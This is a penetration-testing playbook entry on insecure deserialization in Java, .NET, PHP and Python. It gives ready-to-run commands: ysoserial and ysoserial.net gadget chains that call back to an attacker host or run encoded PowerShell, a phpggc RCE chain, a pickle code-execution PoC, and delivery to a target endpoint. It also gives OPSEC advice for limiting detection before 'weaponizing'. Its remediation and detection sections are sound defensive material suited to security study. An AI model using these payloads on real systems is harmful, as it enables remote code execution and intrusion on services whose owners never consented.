---
id: WEB-DESERIAL
title: "Insecure Deserialization"
category: web-application
attack: ["T1190", "T1059"]
platforms: ["web", "linux", "windows"]
tags: ["deserialization", "rce", "gadget-chain", "ysoserial"]
tools: ["ysoserial", "phpggc", "burpsuite"]
risk: high
---
# Insecure Deserialization

> **ATT&CK:** T1190, T1059 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

Insecure deserialization happens when an application reconstructs objects from attacker-controlled serialized data (Java, .NET, PHP, Python pickle, Ruby) without validation. Reusable gadget chains built from classes already on the classpath can be strung together to achieve remote code execution, file writes, or SSRF during the deserialization itself. It is reached through cookies, hidden form fields, API bodies, caches, and ASP.NET ViewState, and typically yields full RCE.

## Commands

```bash
# Fingerprint the format: Java streams start AC ED 00 05 (base64 'rO0AB'); .NET BinaryFormatter base64 starts 'AAEAAAD/////'; PHP serialized looks like a:/O:.
echo -n "<COOKIE>" | base64 -d | xxd | head -1
# Generate a Java gadget chain matching the libraries present (CommonsCollections, Spring, Groovy); start with a benign OOB callback.
java -jar ysoserial.jar CommonsCollections6 'curl http://<LHOST>/x' > payload.bin
# Deliver the serialized blob (or base64-encode it into the vulnerable cookie/param); confirm RCE via the OOB hit before escalating.
curl -s https://<TARGET>/api -H "Content-Type: application/x-java-serialized-object" --data-binary @payload.bin
# Blindly enumerate which libraries/gadgets exist on the classpath via DNS callbacks when you cannot see errors.
java -jar GadgetProbe.jar /usr/share/wordlists/gadgets.txt <SUBDOMAIN>.oast.pro ObjectInputStream
# Build a PHP object-injection chain; -b base64-encodes, -u url-encodes. Feed into any unserialize() sink (cookie/param).
phpggc Monolog/RCE1 system 'id' -b
# ysoserial.net for .NET; match the formatter the app uses (BinaryFormatter, LosFormatter/ViewState, Json.Net, DataContractSerializer).
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -o base64 -c "powershell -enc <BASE64>"
# Pickle PoC: any endpoint calling pickle.loads() on this blob runs the command; the same risk applies to unsafe yaml.load().
python3 -c 'import pickle,base64,os;print(base64.b64encode(pickle.dumps(type("E",(),{"__reduce__":lambda s:(os.system,("id",))})())).decode())'
```

## Detection & OPSEC

The deserialization request may blend in, but successful RCE usually spawns a child process off the runtime, which is high-fidelity: Sysmon Event ID 1 / Windows Security 4688 showing w3wp.exe or java.exe launching cmd.exe/powershell.exe, or Linux auditd execve of /bin/sh under the JVM/PHP-FPM process. Serialized blobs carry recognizable magic (rO0AB, AAEAAAD, PHP a:/O:) that WAFs and IDS can signature. GadgetProbe and OOB confirmation generate many DNS lookups and outbound callbacks visible in DNS/egress logs. Prefer a single OOB probe to confirm the sink before weaponizing, to minimize the process-spawn footprint.

## Remediation

Do not deserialize untrusted data. Where object serialization is unavoidable, use data-only formats (JSON, Protocol Buffers) with explicit schemas and no polymorphic type handling. Java: enforce a strict allow-list via ObjectInputFilter (JEP 290) or Apache Commons IO ValidatingObjectInputStream. .NET: stop using BinaryFormatter/NetDataContractSerializer (disabled/removed in modern .NET) and avoid SoapFormatter/LosFormatter; sign and encrypt ViewState with a non-default machine key and keep ViewStateMac enabled. PHP: avoid unserialize() on user input (prefer json_decode) or pass allowed_classes=false. Python: never pickle or yaml.load untrusted input. Add HMAC integrity protection to serialized tokens, keep gadget libraries patched, and run the service with least privilege.

## References

- https://portswigger.net/web-security/deserialization
- https://github.com/frohoff/ysoserial
- https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html

